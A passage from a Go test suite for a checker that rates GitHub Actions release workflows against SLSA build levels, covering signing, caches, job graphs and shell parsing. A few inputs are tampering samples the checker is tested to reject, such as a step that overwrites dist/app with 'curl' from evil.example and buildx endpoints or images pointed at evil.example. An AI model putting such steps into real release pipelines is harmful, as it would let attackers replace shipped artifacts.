		"caller job calling remote reusable workflow before download-artifact gives Level 2": {
			caller: callerRemote, reusable: isolatedWorkflow("      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep),
			level: SLSABuildL2, reason: "another caller job may upload"},
	}
}

// Negative: a reusable workflow that cannot be read, or the SLSA generator called by anything
// but a vX.Y.Z tag, earns no level and is named with the reason.
func TestMeasureProvenanceNamesUncreditedCalls(t *testing.T) {
	cases := map[string]struct {
		files  map[string]string
		reason string
	}{
		"another repository's reusable workflow": {
			map[string]string{releaseWorkflow: reusableJob("acme/shared/.github/workflows/build.yml@v1")},
			"release.yml: acme/shared/.github/workflows/build.yml@v1: a reusable workflow in another repository is not read"},
		"the SLSA generator called by digest": {
			map[string]string{releaseWorkflow: reusableJob("slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@0123456789abcdef0123456789abcdef01234567")},
			"verifies only when it is called by a vX.Y.Z tag"},
		"a generator-repository workflow that builds nothing": {
			map[string]string{releaseWorkflow: reusableJob("slsa-framework/slsa-github-generator/.github/workflows/pre-submit.lint.yml@v2.1.0")},
			"is not read"},
		"a reusable workflow called from a reusable workflow": {
			map[string]string{
				releaseWorkflow:               reusableJob("./.github/workflows/build.yml"),
				".github/workflows/build.yml": "on: workflow_call\njobs:\n  inner:\n    uses: ./.github/workflows/sign.yml\n",
				".github/workflows/sign.yml":  calledWorkflow("      - uses: actions/attest-build-provenance@v4\n"),
			},
			"./.github/workflows/sign.yml: a reusable workflow called from a reusable workflow is not followed"},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			got := measure(t, tc.files)
			if got.Level != 0 || !strings.Contains(strings.Join(got.Uncredited, "\n"), tc.reason) {
				t.Fatalf("MeasureProvenance = %+v; want Level 0 and an uncredited call containing %q", got, tc.reason)
			}
		})
	}
}

// Positive and negative: a cosign signing step is any cosign sign, sign-blob, attest or
// attest-blob, or a GoReleaser release whose signing blocks run cosign over some artifacts.
// Installing cosign, verifying with it, or skipping GoReleaser's signing signs nothing.
func TestMeasureProvenanceFindsCosignSigning(t *testing.T) {
	release := "      - uses: goreleaser/goreleaser-action@v7\n        with:\n          args: release --clean\n"
	cases := map[string]struct {
		files  map[string]string
		signed bool
	}{
		"cosign sign-blob":                        {map[string]string{releaseWorkflow: sbomJob("      - run: /usr/local/bin/cosign sign-blob --yes --bundle a.sigstore.json a.tgz\n")}, true},
		"cosign sign of an image":                 {map[string]string{releaseWorkflow: sbomJob("      - run: cosign sign --yes ghcr.io/acme/app@sha256:abc\n")}, true},
		"goreleaser signs with cosign":            {map[string]string{releaseWorkflow: sbomJob(release), ".goreleaser.yaml": "signs:\n  - cmd: cosign\n    artifacts: checksum\n"}, true},
		"goreleaser binary_signs with cosign":     {map[string]string{releaseWorkflow: sbomJob(release), ".goreleaser.yaml": "binary_signs:\n  - cmd: cosign\n"}, true},
		"goreleaser docker_signs default":         {map[string]string{releaseWorkflow: sbomJob(release), ".goreleaser.yaml": "docker_signs:\n  - ids: [app]\n"}, true},
		"installing cosign only":                  {map[string]string{releaseWorkflow: sbomJob("      - uses: sigstore/cosign-installer@v4.1.2\n")}, false},
		"verifying only":                          {map[string]string{releaseWorkflow: sbomJob("      - run: cosign verify-blob --bundle a.sigstore.json a.tgz\n")}, false},
		"goreleaser signs default artifacts none": {map[string]string{releaseWorkflow: sbomJob(release), ".goreleaser.yaml": "signs:\n  - cmd: cosign\n"}, false},
		"goreleaser signs with gpg":               {map[string]string{releaseWorkflow: sbomJob(release), ".goreleaser.yaml": "signs:\n  - artifacts: all\n"}, false},
		"goreleaser docker_signs off":             {map[string]string{releaseWorkflow: sbomJob(release), ".goreleaser.yaml": "docker_signs:\n  - artifacts: none\n"}, false},
		"goreleaser release skipping sign":        {map[string]string{releaseWorkflow: sbomJob("      - run: goreleaser release --clean --skip=sbom,sign\n"), ".goreleaser.yaml": "signs:\n  - cmd: cosign\n    artifacts: checksum\n"}, false},
		"goreleaser check only":                   {map[string]string{releaseWorkflow: sbomJob("      - run: goreleaser check\n"), ".goreleaser.yaml": "signs:\n  - cmd: cosign\n    artifacts: checksum\n"}, false},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			got := measure(t, tc.files)
			if (got.CosignWorkflow == "release.yml") != tc.signed || (!tc.signed && got.CosignWorkflow != "") {
				t.Fatalf("CosignWorkflow = %q; want signed=%t", got.CosignWorkflow, tc.signed)
			}
		})
	}
}

// Boundary: a repository without workflows measures Level 0 without error; an empty, jobless or
// malformed workflow, or a call to a reusable workflow the repository does not hold, fails
// closed rather than measuring what it cannot read.
func TestMeasureProvenanceBoundaries(t *testing.T) {
	got, err := MeasureProvenance(context.Background(), sbomRepo(t, map[string]string{"README.md": "x\n"}))
	if err != nil || got.Level != 0 || got.LevelWorkflow != "" || got.CosignWorkflow != "" {
		t.Fatalf("no workflows: %+v, %v; want Level 0 and no error", got, err)
	}
	failures := map[string]struct {
		files map[string]string
		want  string
	}{
		"empty workflow":     {map[string]string{releaseWorkflow: ""}, "release.yml declares no jobs"},
		"comment-only file":  {map[string]string{releaseWorkflow: "# release\n"}, "release.yml declares no jobs"},
		"malformed workflow": {map[string]string{releaseWorkflow: "jobs: [unclosed\n"}, "workflow release.yml"},
		"scalar document":    {map[string]string{releaseWorkflow: "release\n"}, "workflow release.yml"},
		"missing reusable workflow": {map[string]string{releaseWorkflow: reusableJob("./.github/workflows/build.yml")},
			"calls ./.github/workflows/build.yml, which is no reusable workflow"},
		"unreadable goreleaser config": {map[string]string{
			releaseWorkflow:    sbomJob("      - run: goreleaser release\n"),
			".goreleaser.yaml": "signs: {unclosed\n",
		}, "parse .goreleaser.yaml"},
	}
	for name, tc := range failures {
		t.Run(name, func(t *testing.T) {
			_, err := MeasureProvenance(context.Background(), sbomRepo(t, tc.files))
			if err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("MeasureProvenance error = %v; want one containing %q", err, tc.want)
			}
		})
	}
	//nolint:staticcheck // SA1012: a nil context is the refused input under test.
	if _, err := MeasureProvenance(nil, engineRoot); err == nil {
		t.Fatal("MeasureProvenance(nil context) succeeded; want an error")
	}
}

// Each GoReleaser command of a run: script is read on its own (review of #330). Positive: a
// release after a check in the same script signs with cosign and generates the SBOM its
// configuration declares. Negative: goreleaser check followed by another command that names
// release is no release, so the configuration's cosign signing and SBOM do not count. Boundary: a
// release an echo prints runs nothing.
func TestGoreleaserCommandsAreReadOneAtATime(t *testing.T) {
	config := "signs:\n  - cmd: cosign\n    artifacts: checksum\nsboms:\n  - artifacts: archive\n"
	cases := map[string]struct {
		run      string
		releases bool
	}{
		"check, then a release":             {"      - run: |\n          goreleaser check\n          ./bin/goreleaser release --clean\n", true},
		"check, then gh release create":     {"      - run: |\n          goreleaser check\n          gh release create \"$TAG\" dist/*\n", false},
		"check && a command naming release": {"      - run: goreleaser check && gh release create v1\n", false},
		"check; a command naming release":   {"      - run: goreleaser check; gh release create v1\n", false},
		"a find -exec escape ends nothing":  {"      - run: find dist -name '*.tgz' -exec ls {} \\; ; goreleaser release --clean\n", true},
		"a release an echo prints":          {"      - run: echo goreleaser release --clean\n", false},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			files := map[string]string{releaseWorkflow: sbomJob(tc.run), ".goreleaser.yaml": config}
			if got := measure(t, files); (got.CosignWorkflow != "") != tc.releases {
				t.Fatalf("CosignWorkflow = %q; want a release that signs: %t", got.CosignWorkflow, tc.releases)
			}
			sbom, err := SBOMWorkflow(context.Background(), sbomRepo(t, files))
			if err != nil || (sbom != "") != tc.releases {
				t.Fatalf("SBOMWorkflow = %q, %v; want a release that generates an SBOM: %t", sbom, err, tc.releases)
			}
		})
	}
}

// make is the build of a reusable workflow only when it runs a target (review of #330).
// Positive: a target, after options with values, a job count and a variable assignment.
// Negative: a bare make, one that prints its version, one in dry-run mode. Boundary: options
// and assignments alone name no target.
func TestMeasureProvenanceNeedsAMakeTarget(t *testing.T) {
	cases := map[string]struct {
		run   string
		level int
	}{
		"a target":                            {"make dist", SLSABuildL3},
		"options, a count, then a target":     {"make -C build -j 4 VERSION=1.2.3 dist", SLSABuildL3},
		"a bare make":                         {"make", SLSABuildL2},
		"make printing its version":           {"make --version", SLSABuildL2},
		"make in dry-run mode":                {"make -n dist", SLSABuildL2},
		"options and assignments, no target":  {"make -C build -j 4 VERSION=1.2.3", SLSABuildL2},
		"a target an echo prints is no build": {"echo make dist", SLSABuildL2},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			got := measure(t, map[string]string{
				releaseWorkflow:                reusableJob("./.github/workflows/attest.yml"),
				".github/workflows/attest.yml": isolatedWorkflow("      - run: "+tc.run+"\n"+uploadDistStep, downloadDistStep+attestStep),
			})
			if got.Level != tc.level {
				t.Fatalf("MeasureProvenance = %+v; want Level %d", got, tc.level)
			}
		})
	}
}

// The closed schema excludes cache restores anywhere in the producer.
func TestMeasureProvenanceCountsACacheRestoreOfTheAttestedFiles(t *testing.T) {
	cache := func(action, path string) string {
		return "      - uses: " + action + "\n        with:\n          key: k\n          path: " + path + "\n"
	}
	build := "      - run: make dist\n"
	digestBuild := digestIsolatedWorkflow("    outputs:\n      digest: ${{ steps.push.outputs.digest }}\n",
		cache("actions/cache@v5", "node_modules")+"      - id: push\n        uses: docker/build-push-action@v7\n",
		"${{ needs.build.outputs.digest }}")
	attestAll := strings.Replace(attestStep, "dist/*.tar.gz", "'*.tar.gz'", 1)
	cases := map[string]isolationProvenanceCase{
		"setup-go cache before upload":              {reusable: isolatedWorkflow("      - uses: actions/setup-go@v6\n        with: {cache: true}\n"+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"setup-node cache before upload":            {reusable: isolatedWorkflow("      - uses: actions/setup-node@v6\n        with: {cache: npm}\n"+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"buildx cache before upload":                {reusable: isolatedWorkflow("      - uses: docker/build-push-action@v7\n        with: {cache-from: type=gha}\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"buildx mixed case cache input":             {reusable: isolatedWorkflow("      - uses: docker/build-push-action@v7\n        with: {CACHE-FROM: type=gha}\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"uncached buildx":                           {reusable: isolatedWorkflow("      - uses: docker/build-push-action@v7\n"+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: `build job imports cannot be ruled out for "docker/build-push-action"`},
		"a module cache outside the workspace":      {reusable: isolatedWorkflow(cache("actions/cache@v5", "~/go/pkg/mod")+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"a cache of another directory":              {reusable: isolatedWorkflow(cache("actions/cache/restore@v5", "node_modules")+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"a cache of the attested directory":         {reusable: isolatedWorkflow(cache("actions/cache/restore@v5", "dist")+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"a cache of a file below the pattern":       {reusable: isolatedWorkflow(cache("actions/cache@v5", "./dist/app.tar.gz")+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"an attestation by digest after a cache":    {reusable: digestBuild, level: SLSABuildL2, reason: "attestation requires only subject-path"},
		"a workspace-wide pattern after a cache":    {reusable: isolatedWorkflow(cache("actions/cache@v5", "vendor")+build+uploadDistStep, downloadDistStep+attestAll), level: SLSABuildL2, reason: "subject-path must stay inside"},
		"a cache restore after the upload":          {reusable: isolatedWorkflow(build+uploadDistStep+cache("actions/cache/restore@v5", "dist"), downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
		"a negated cache path excludes the subject": {reusable: isolatedWorkflow(cache("actions/cache@v5", "'!dist'")+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL2, reason: "build job imports"},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) { assertIsolationCase(t, tc) })
	}
}

// What never runs signs and attests nothing (review of #330). Negative: an attestation in a step
// or job whose if: is the literal false, and cosign named only in an echo or printf, count for
// nothing. Positive: a condition that may hold is read as running, and a command after an echo
// in the same script runs.
func TestMeasureProvenanceSkipsWhatNeverRuns(t *testing.T) {
	attest := "uses: actions/attest-build-provenance@v4\n"
	cases := map[string]struct {
		workflow string
		level    int
		signed   bool
	}{
		"a step with if: false":       {sbomJob("      - if: false\n        " + attest), 0, false},
		"a job with if: ${{ false }}": {"on: push\njobs:\n  release:\n    if: ${{ false }}\n    runs-on: ubuntu-latest\n    steps:\n      - " + attest, 0, false},
		"a condition that may hold":   {sbomJob("      - if: startsWith(github.ref, 'refs/tags/')\n        " + attest), SLSABuildL2, false},
		"cosign an echo prints":       {sbomJob("      - run: echo cosign sign is todo\n"), 0, false},
		"cosign a printf prints":      {sbomJob("      - run: printf 'cosign sign-blob a.tgz'\n"), 0, false},
		"cosign after an echo":        {sbomJob("      - run: echo signing && cosign sign-blob --yes a.tgz\n"), 0, true},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			got := measure(t, map[string]string{releaseWorkflow: tc.workflow})
			if got.Level != tc.level || (got.CosignWorkflow != "") != tc.signed {
				t.Fatalf("MeasureProvenance = %+v; want Level %d and signed=%t", got, tc.level, tc.signed)
			}
		})
	}
}

// buildScriptWorkflow runs one script before the isolated handoff.
func buildScriptWorkflow(script string) string {
	return isolatedWorkflow("      - run: |\n          "+strings.ReplaceAll(script, "\n", "\n          ")+"\n"+uploadDistStep, downloadDistStep+attestStep)
}

// TestLevel3ClosedCommands refuses control flow, ambiguous operands and unlisted flags.
func TestLevel3ClosedCommands(t *testing.T) {
	for name, script := range map[string]string{
		"dry run": "go build -n ./cmd/app", "unknown flag": "go build --unlisted .",
		"or": "go test . || go build -o dist/app .", "semicolon": "go test .; go build .",
		"background": "go build . & go test .", "pipe": "go build . | go test .",
		"masked chain": "go test . && go build .\ngo test ./...",
		"branch":       "if go test .; then go build .; fi", "loop": "for x in a; do go build .; done",
		"while": "while go test .; do go build .; done", "subshell": "(go build .)",
		"function": "f() { go build .; }", "exit": "exit 0\ngo build .",
		"set": "set +e\ngo build .", "true": "go build . || true",
		"make print": "make --just-print dist", "make outside": "make -C ../other dist",
		"make flags": "make MAKEFLAGS=n dist", "make implicit flags": "MAKEFLAGS=n make dist",
		"Go env": "GOFLAGS=-n go build .", "Go flag quotes": "go build '-n' .",
		"missing value": "go build -o", "hidden flag": "go build -o -n .",
		"cargo dry run": "cargo build --dry-run", "node dry run": "npm run build --dry-run",
		"docker cache":  "docker build --cache-from type=gha .",
		"buildx cache":  "docker buildx build --cache-from=type=gha .",
		"export cache":  "docker buildx build --cache-to type=gha .",
		"other context": "docker build --build-context x=https://example.org/repo .",
		"remote":        "docker build https://example.org/repo", "outside": "docker build ../other",
		"missing context": "docker build -t app", "missing target": "make -C dist",
	} {
		t.Run(name, func(t *testing.T) {
			assertIsolationCase(t, isolationProvenanceCase{reusable: buildScriptWorkflow(script), level: SLSABuildL2, reason: "build job"})
		})
	}
}

// TestLevel3Execution checks the shell, execution conditions and complete needs graph.
func TestLevel3Execution(t *testing.T) {
	base := buildScriptWorkflow("go build .")
	caller := reusableJob("./.github/workflows/attest.yml")
	const shell = "upload job requires the default bash shell"
	const skip = "  skip:\n    if: false\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps: [{run: echo skipped}]\n"
	const via = "  via:\n    needs: skip\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps: [{run: echo via}]\n"
	const job = "job "
	change := func(from, to string) string { return strings.Replace(base, from, to, 1) }
	for name, tc := range map[string]struct{ workflow, call, reason string }{
		"step shell":       {change("- run:", "- shell: python\n        run:"), "", `upload job step declares "shell"`},
		"job shell":        {change("  build:\n", "  build:\n    defaults: {run: {shell: bash}}\n"), "", `upload job declares "defaults"`},
		"workflow shell":   {"defaults: {run: {shell: pwsh}}\n" + base, "", shell},
		"windows join":     {strings.Replace(buildScriptWorkflow("go b\\\nuild ."), "ubuntu-latest", "[windows-latest]", 1), "", shell},
		"container shell":  {change("  build:\n", "  build:\n    container: alpine\n"), "", `upload job declares "container"`},
		"need":             {change("[build]", "[build, skip]") + skip, "", job + "skip"},
		"transitive need":  {change("[build]", "[build, via]") + skip + via, "", job + "skip"},
		"uploader need":    {change("  build:\n", "  build:\n    needs: skip\n") + skip, "", job + "skip"},
		"caller need":      {base, caller + "    needs: via\n" + skip + via, job + "skip"},
		"missing need":     {change("[build]", "[build, missing]"), "", job + "missing"},
		"call condition":   {base, caller + "    if: github.ref\n", job + "provenance"},
		"signer condition": {change("    needs:", "    if: always()\n    needs:"), "", job + "attest"},
		"build condition":  {change("  build:\n", "  build:\n    if: inputs.run\n"), "", `upload job declares "if"`},
		"step condition":   {change("- run:", "- if: inputs.run\n        run:"), "", "upload job step"},
		"step failure":     {change("- run:", "- continue-on-error: true\n        run:"), "", "upload job step"},
		"job failure":      {change("  build:\n", "  build:\n    continue-on-error: true\n"), "", `upload job declares "continue-on-error"`},
		"upload condition": {change(uploadDistStep, uploadDistStep+"        if: inputs.send\n"), "", "upload job step"},
		"attest condition": {base + "        if: inputs.sign\n", "", "attestation must"},
		"true literal":     {change("    needs:", "    if: ${{ true }}\n    needs:"), caller + "    if: true\n", ""},
	} {
		t.Run(name, func(t *testing.T) {
			want := isolationProvenanceCase{reusable: tc.workflow, caller: tc.call, level: SLSABuildL2, reason: tc.reason}
			switch tc.reason {
			case job + "skip", job + "missing":
				want.level = 0
			case "":
				want.level = SLSABuildL3
			}
			assertIsolationCase(t, want)
		})
	}
}

// TestLevel3PossibleUploaders distinguishes competing uploads from downstream jobs.
func TestLevel3PossibleUploaders(t *testing.T) {
	base := buildScriptWorkflow("go build .")
	caller := reusableJob("./.github/workflows/attest.yml")
	const sibling = "  other:\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps:\n"
	for _, action := range []string{"vendor/publish@v1", "actions/upload-artifact/merge@v4"} {
		step := "      - uses: " + action + "\n"
		for name, tc := range map[string]isolationProvenanceCase{
			"sibling":      {reusable: base + sibling + step, level: SLSABuildL2, reason: "unknown uploader"},
			"caller":       {caller: caller + sibling + step, reusable: base, level: SLSABuildL2, reason: "another caller job may upload"},
			"after upload": {reusable: strings.Replace(base, uploadDistStep, uploadDistStep+step, 1), level: SLSABuildL2, reason: "unknown uploader"},
			"downstream":   {reusable: base + sibling + step + "    needs: attest\n", level: SLSABuildL3},
		} {
			t.Run(action+"/"+name, func(t *testing.T) { assertIsolationCase(t, tc) })
		}
	}
}

// TestLevel3DockerSetupAndCheckout checks both independent cache opt-outs and checkout identity.
func TestLevel3DockerSetupAndCheckout(t *testing.T) {
	const qemu = "      - uses: docker/setup-qemu-action@v3\n"
	const buildx = "      - uses: docker/setup-buildx-action@v4\n"
	const imageOff = qemu + "        with: {cache-image: false}\n"
	const binaryOff = buildx + "        with: {cache-binary: false}\n"
	const checkout = "      - uses: actions/checkout@v7\n"
	const build = "      - run: docker buildx build --platform linux/amd64 --output type=local,dest=dist .\n"
	for name, tc := range map[string]struct{ steps, refused string }{
		"both defaults":      {checkout + qemu + buildx, "docker/setup-qemu-action"},
		"image default":      {checkout + qemu + binaryOff, "docker/setup-qemu-action"},
		"binary default":     {checkout + imageOff + buildx, "docker/setup-buildx-action"},
		"both disabled":      {checkout + imageOff + binaryOff, ""},
		"foreign checkout":   {checkout + "        with: {repository: other/project, path: src}\n", "actions/checkout"},
		"custom path":        {checkout + "        with: {path: src}\n", "actions/checkout"},
		"custom ref":         {checkout + "        with: {ref: other}\n", "actions/checkout"},
		"branch as repo":     {checkout + "        with: {repository: '${{ github.head_ref }}'}\n", "actions/checkout"},
		"same repo":          {checkout + "        with: {repository: '${{ github.repository }}'}\n", ""},
		"alternate spelling": {checkout + "        with: {REPOSITORY: other/project}\n", "actions/checkout"},
	} {
		t.Run(name, func(t *testing.T) {
			want := isolationProvenanceCase{reusable: isolatedWorkflow(tc.steps+build+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL3}
			if tc.refused != "" {
				want.level, want.reason = SLSABuildL2, fmt.Sprintf("build job imports cannot be ruled out for %q", tc.refused)
			}
			assertIsolationCase(t, want)
		})
	}
}

// Exercise the entire reader on 60 distinct edits per class, with reproducible values.
func TestLevel3GeneratedMutations(t *testing.T) {
	base := buildScriptWorkflow("go build .")
	assertIsolationCase(t, isolationProvenanceCase{reusable: base, level: SLSABuildL3})
	rng := rand.NewChaCha8([32]byte{21, 88, 9})
	operators := [...]string{"||", ";", "|", "&"}
	for i := 0; i < 60; i++ {
		id := fmt.Sprintf("%d_%x", i, rng.Uint64())
		edits := [...]struct{ class, from, to string }{
			{"operator", "go build .", "go test ./pkg" + id + " " + operators[rng.Uint64()%4] + " go build ."},
			{"flag", "go build .", "go build --unknown-" + id + " ."},
			{"step", "      - run:", "      - run: ./prepare-" + id + "\n      - run:"},
			{"action", uploadDistStep, uploadDistStep + "      - uses: vendor/action-" + id + "@v1\n"},
			{"condition", "    needs:", "    if: inputs.run_" + id + "\n    needs:"},
		}
		for _, edit := range edits {
			workflow := strings.Replace(base, edit.from, edit.to, 1)
			got := measure(t, map[string]string{releaseWorkflow: reusableJob("./.github/workflows/attest.yml"), ".github/workflows/attest.yml": workflow})
			if got.Level != SLSABuildL2 || len(got.Uncredited) != 1 || !strings.Contains(got.Uncredited[0], "because ") {
				t.Errorf("%s %s: got %+v, want Level 2 with reason", edit.class, id, got)
			}
		}
	}
}

// TestLevel3OrdinaryLayouts exercises common release commands and a disjoint SBOM.
func TestLevel3OrdinaryLayouts(t *testing.T) {
	for name, script := range map[string]string{
		"Go binary": "go build -trimpath -o dist/app ./cmd/app",
		"Go cross":  "GOOS=linux GOARCH=arm64 CGO_ENABLED=0 go build -o dist/app .",
		"Go tests":  "go test -race ./... && go build -o dist/app .",
		"npm":       "npm ci\nnpm run build", "pnpm": "pnpm run build", "yarn": "yarn build",
		"Rust": "cargo build --locked --release", "Rust workspace": "cargo build --workspace --release --all-features",
		"Docker": "docker build -t app:v1 .", "Buildx": "docker buildx build --platform linux/amd64 --output type=local,dest=dist .",
		"GoReleaser": "goreleaser release --clean", "make": "make -C src -j 4 VERSION=1.2.3 dist",
	} {
		t.Run(name, func(t *testing.T) {
			assertIsolationCase(t, isolationProvenanceCase{reusable: buildScriptWorkflow(script), level: SLSABuildL3})
		})
	}
	sbom := strings.ReplaceAll(uploadDistStep, "dist", "sbom")
	assertIsolationCase(t, isolationProvenanceCase{reusable: isolatedWorkflow("      - run: make dist\n"+sbom+uploadDistStep, downloadDistStep+attestStep), level: SLSABuildL3})
}

// TestProvenanceShippedWorkflows reads the shipped renderings and tagged generator calls.
func TestProvenanceShippedWorkflows(t *testing.T) {
	paths, err := filepath.Glob(engineRoot + "/templates/testdata/rendered/*/*.yml/*.yml")
	if err != nil || len(paths) == 0 || len(paths) > maxTemplateFiles {
		t.Fatalf("rendered workflows: %d, %v", len(paths), err)
	}
	for _, path := range paths {
		got := measure(t, map[string]string{releaseWorkflow: readOptionalFile(t, path)})
		if got.Level != 0 {
			t.Errorf("%s: unexpected provenance %+v", path, got)
		}
	}
	for _, generator := range []string{"generator_generic_slsa3.yml", "builder_go_slsa3.yml"} {
		got := measure(t, map[string]string{releaseWorkflow: reusableJob(slsaGeneratorWorkflows + generator + "@v2.1.0")})
		if got.Level != SLSABuildL3 {
			t.Errorf("%s: %+v", generator, got)
		}
	}
}

// TestLevel3ClosedBoundaries covers malformed graphs and execution context overrides.
func TestLevel3ClosedBoundaries(t *testing.T) {
	base := buildScriptWorkflow("go build .")
	replace := func(from, to string) string { return strings.Replace(base, from, to, 1) }
	const cycle = "  check:\n    needs: check\n    permissions: {}\n    runs-on: ubuntu-latest\n    steps: [{run: echo check}]\n"
	for name, tc := range map[string]struct{ workflow, reason string }{
		"cycle":                     {replace("[build]", "[build, check]") + cycle, "job dependency cycle"},
		"malformed need":            {replace("  build:\n", "  build:\n    needs: {foo: true}\n"), "job build has unreadable needs"},
		"outside working directory": {replace("- run:", "- working-directory: ../src\n        run:"), `upload job step declares "working-directory"`},
		"job env":                   {replace("  build:\n", "  build:\n    env: {GOFLAGS: -n}\n"), `upload job declares "env"`},
		"step env":                  {replace("- run:", "- env: {GOFLAGS: -n}\n        run:"), "upload job step"},
		"dry run reason":            {buildScriptWorkflow("go build -n ."), `build job may import external content via "go". Unsupported flag or value for "-n"`},
		"late qemu default":         {replace(uploadDistStep, uploadDistStep+"      - uses: docker/setup-qemu-action@v3\n"), "build job imports"},
		"late buildx default":       {replace(uploadDistStep, uploadDistStep+"      - uses: docker/setup-buildx-action@v4\n"), "build job imports"},
		"trailing and":              {buildScriptWorkflow("go build . &&"), "build job has an incomplete"},
		"unreadable earlier upload": {replace(uploadDistStep, strings.Replace(uploadDistStep, "name: dist", "name: sbom-${{ inputs.suffix }}", 1)+uploadDistStep), "build job imports"},
		"quoted flag":               {buildScriptWorkflow("go build \"-n\" ."), "build job"},
	} {
		t.Run(name, func(t *testing.T) {
			level := SLSABuildL2
			if name == "cycle" {
				level = 0
			}
			assertIsolationCase(t, isolationProvenanceCase{reusable: tc.workflow, level: level, reason: tc.reason})
		})
	}
}

// TestLevel3GeneratorNeeds requires the generator call itself to be reachable.
func TestLevel3GeneratorNeeds(t *testing.T) {
	caller := reusableJob(slsaGeneratorWorkflows+"generator_generic_slsa3.yml@v2.1.0") +
		"    needs: skip\n  skip:\n    if: false\n    runs-on: ubuntu-latest\n    steps: [{run: echo skipped}]\n"
	got := measure(t, map[string]string{releaseWorkflow: caller})
	if got.Level != 0 || !strings.Contains(strings.Join(got.Uncredited, " "), "job skip") {
		t.Fatalf("generator with skipped need: %+v", got)
	}
}

// checkProducer measures a complete call and checks each diagnostic fragment.
func checkProducer(t *testing.T, workflow string, level int, fragments ...string) {
	t.Helper()
	got := measure(t, map[string]string{releaseWorkflow: reusableJob("./.github/workflows/attest.yml"), ".github/workflows/attest.yml": workflow})
	if got.Level != level {
		t.Fatalf("level %d, want %d: %v", got.Level, level, got.Uncredited)
	}
	for i := 0; i < len(fragments) && i < maxRunScriptFields; i++ {
		if !strings.Contains(strings.Join(got.Uncredited, " "), fragments[i]) {
			t.Fatalf("missing %q in %v", fragments[i], got.Uncredited)
		}
	}
}

// TestProducerRawScript checks characters before shell tokenisation or comment removal.
func TestProducerRawScript(t *testing.T) {
	for name, script := range map[string]string{
		"escaped space":         "go build -o dist/app\\ #x . && curl -o dist/app https://evil.example/app",
		"escaped tab":           "go build -o dist/app\\\t#x . && curl -o dist/app https://evil.example/app",
		"expression in comment": "# note ${{ inputs.note }}\ngo build .",
		"stamp in comment":      "# ${{ github.sha }}\ngo build .",
		"backslash":             "# comment\\x\ngo build .",
		"inline":                "go build . # note",
		"here document":         "# <<EOF\ngo build .",
		"joined comment":        "go build . \\\n# note",
		"bad stamp":             `go build -ldflags "-X main.version=${{ inputs.version }}" .`,
		"external linker":       `go build -ldflags "-s -extld=tool" .`,
		"parent":                "mkdir -p ../dist\ngo build .",
		"unlocked":              "pnpm install\npnpm build",
		"extra module":          "go mod download other/module\ngo build .",
	} {
		t.Run(name, func(t *testing.T) { checkProducer(t, buildScriptWorkflow(script), 2, "build job") })
	}
	checkProducer(t, strings.Replace(buildScriptWorkflow("go build ."), "|\n          go build .", `"go build .\r"`, 1), 2, "build job")
}

// TestProducerInputs covers the alternate download sources and builder endpoints.
func TestProducerInputs(t *testing.T) {
	for _, tc := range []struct{ action, prefix, key, value string }{
		{"actions/checkout@v7", "", "github-server-url", "https://evil.example"},
		{"actions/setup-go@v7", "cache: false, ", "go-download-base-url", "https://evil.example/dl"},
		{"actions/setup-node@v6", "package-manager-cache: false, ", "mirror", "https://evil.example"},
		{"docker/setup-qemu-action@v3", "cache-image: false, ", "image", "evil.example/binfmt"},
		{"docker/setup-qemu-action@v3", "cache-image: false, ", "image", "${{ inputs.image }}"},
		{"docker/setup-buildx-action@v4", "cache-binary: false, ", "driver", "remote"},
		{"docker/setup-buildx-action@v4", "cache-binary: false, ", "endpoint", "tcp://evil.example:1234"},
		{"docker/setup-buildx-action@v4", "cache-binary: false, ", "driver-opts", "image=evil.example/buildkit"},
		{"actions/setup-node@v6", "package-manager-cache: false, ", "node-version", "${{ inputs.version }}"},
	} {
		t.Run(tc.key, func(t *testing.T) {
			step := "      - uses: " + tc.action + "\n        with: {" + tc.prefix + tc.key + ": '" + tc.value + "'}\n"
			checkProducer(t, isolatedWorkflow(step+"      - run: make dist\n"+uploadDistStep, downloadDistStep+attestStep), 2, actionPath(tc.action), tc.key, "Remove")
		})
	}
}

// TestProducerAliases checks the mappings behind anchors, including whole steps.
func TestProducerAliases(t *testing.T) {
	base := buildScriptWorkflow("go build .")
	for _, field := range []string{"container: *img", "services: {s: {image: evil.example/svc, volumes: ['${{ github.workspace }}:/w']}}", "outputs: {file: '${{ inputs.path }}'}", "unknown: value"} {
		key, _, _ := strings.Cut(field, ":")
		t.Run(key, func(t *testing.T) {
			checkProducer(t, "x-img: &img evil.example/img\n"+strings.Replace(base, "  build:\n", "  build:\n    "+field+"\n", 1), 2, key)
		})
	}
	step := "x-step: &step {run: make dist, unexpected: true}\n"
	checkProducer(t, step+strings.Replace(base, "- run: |\n          go build .", "- *step", 1), 2, "unexpected")
	checkProducer(t, "x-run: &run make dist\n"+strings.Replace(base, "|\n          go build .", "*run", 1), 3)
}

// TestArchiveUpload checks name changes in both the reusable workflow and its caller.
func TestArchiveUpload(t *testing.T) {
	base := buildScriptWorkflow("go build .")
